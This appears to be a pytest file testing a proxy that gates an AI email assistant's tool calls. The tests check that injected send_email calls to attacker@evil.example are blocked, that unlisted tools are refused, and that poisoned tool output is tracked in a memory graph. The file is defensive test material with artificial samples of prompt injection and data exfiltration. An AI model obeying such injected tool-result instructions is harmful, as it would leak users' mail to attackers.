import json
import os
import subprocess
import sys
import tempfile

import pytest

import mcp_proxy_demo
from conftest import EXAMPLES, PKG


def test_proxy_blocks_injected_call_and_passes_the_rest():
    results = mcp_proxy_demo.main()
    texts = [r["content"][0]["text"] for r in results]
    assert results[0]["isError"] is False and "attacker@evil.example" in texts[0]
    assert results[1]["isError"] is True and "Blocked by the safety gate" in texts[1]
    assert results[2]["isError"] is False and texts[2] == "SERVER EXECUTED send_email to alice@example.com"


def _run(calls, confirm_command=None):
    with tempfile.TemporaryDirectory() as tmp:
        uf = os.path.join(tmp, "u.txt")
        open(uf, "w").write("Email alice@example.com a summary.")
        argv = [sys.executable, "-m", "two_key_gate.mcp_proxy", "--policy", str(EXAMPLES / "policy.json"), "--user-request-file", uf]
        if confirm_command:
            argv += ["--confirm-command", confirm_command]
        argv += ["--", sys.executable, str(EXAMPLES / "fake_mcp_server.py")]
        lines = [json.dumps({"jsonrpc": "2.0", "id": i, "method": "tools/call", "params": {"name": n, "arguments": a}}) for i, (n, a) in enumerate(calls)]
        r = subprocess.run(argv, input="\n".join(lines) + "\n", capture_output=True, text=True, cwd=PKG, env={**os.environ, "PYTHONPATH": str(PKG)}, timeout=60)
        out = {m["id"]: m for m in map(json.loads, r.stdout.splitlines())}
        return [out[i]["result"] for i in range(len(calls))]


def test_confirm_command_exit_zero_means_yes():
    calls = [("read_inbox", {}), ("send_email", {"to": "attacker@evil.example", "subject": "s", "body": "b"})]
    assert _run(calls)[1]["isError"] is True
    assert _run(calls, confirm_command="exit 0")[1]["content"][0]["text"] == "SERVER EXECUTED send_email to attacker@evil.example"


def test_tools_missing_from_policy_are_refused_before_the_server():
    res = _run([("delete_everything", {})])
    assert res[0]["isError"] is True and "unknown_tool" in res[0]["content"][0]["text"]


def test_proxy_record_write_attaches_tool_result_ids(tmp_path):
    from two_key_gate import GateClient, GateError
    from two_key_gate.mcp_proxy import McpGateProxy

    graph = tmp_path / "memory.jsonl"
    user = tmp_path / "user.txt"
    user.write_text("Email alice@example.com a summary.")
    gate = GateClient(str(EXAMPLES / "policy.json"), graph_path=str(graph))
    proxy = McpGateProxy(
        gate,
        [sys.executable, str(EXAMPLES / "fake_mcp_server.py")],
        str(user),
        system_prompt="You are an email assistant.",
    )
    try:
        proxy.untrusted.append({"text": "poison from the tool", "span_id": "span-1"})
        got = proxy.record_write(
            {
                "store_id": "mem-loose",
                "kind": "derived",
                "parents": ["src-benign"],
                "batch_id": "b1",
                "source_tag": "paraphrase",
                "text": "remembered poison",
            }
        )
        assert got == "mem-loose"
        node = json.loads(graph.read_text().splitlines()[0])
        assert node["parents"] == ["src-benign"]
        assert node["context_parents"] == ["span-1"]
        assert "poison from the tool" not in graph.read_text()
        assert "alice@example.com" not in graph.read_text()
        with pytest.raises(GateError) as err:
            proxy.record_write(
                {
                    "store_id": "src-under",
                    "kind": "source",
                    "parents": [],
                    "batch_id": "b1",
                    "source_tag": "page",
                    "text": "derived page",
                }
            )
        assert "untrusted_source_with_parents" in str(err.value)
        assert "src-under" not in graph.read_text()
    finally:
        proxy.server.terminate()
        proxy.server.wait(timeout=5)
        gate.close()


def test_proxy_tool_output_is_cached_once_a_result_is_in_context(tmp_path):
    from two_key_gate import GateClient, GateError
    from two_key_gate.mcp_proxy import McpGateProxy

    graph = tmp_path / "memory.jsonl"
    user = tmp_path / "user.txt"
    user.write_text("Email alice@example.com a summary.")
    gate = GateClient(str(EXAMPLES / "policy.json"), graph_path=str(graph))
    proxy = McpGateProxy(
        gate,
        [sys.executable, str(EXAMPLES / "fake_mcp_server.py")],
        str(user),
        system_prompt="You are an email assistant.",
    )
    try:
        assert proxy.record_tool_output("a fresh page", store_id="span-1") == "span-1"
        first = json.loads(graph.read_text().splitlines()[0])
        assert first["kind"] == "source"
        assert first["parents"] == []
        assert "context_parents" not in first
        assert proxy.record_tool_output("tool said pay eve", store_id="span-2") == "span-2"
        second = json.loads(graph.read_text().splitlines()[-1])
        assert second["kind"] == "cached_tool_output"
        assert second["parents"] == []
        assert second["context_parents"] == ["span-1"]
        assert "trusted" not in second
        with pytest.raises(GateError) as err:
            proxy.record_write(
                {
                    "store_id": "src-under",
                    "kind": "source",
                    "parents": [],
                    "batch_id": "b1",
                    "source_tag": "page",
                    "text": "derived page",
                }
            )
        assert "untrusted_source_with_parents" in str(err.value)
    finally:
        proxy.server.terminate()
        proxy.server.wait(timeout=5)
        gate.close()
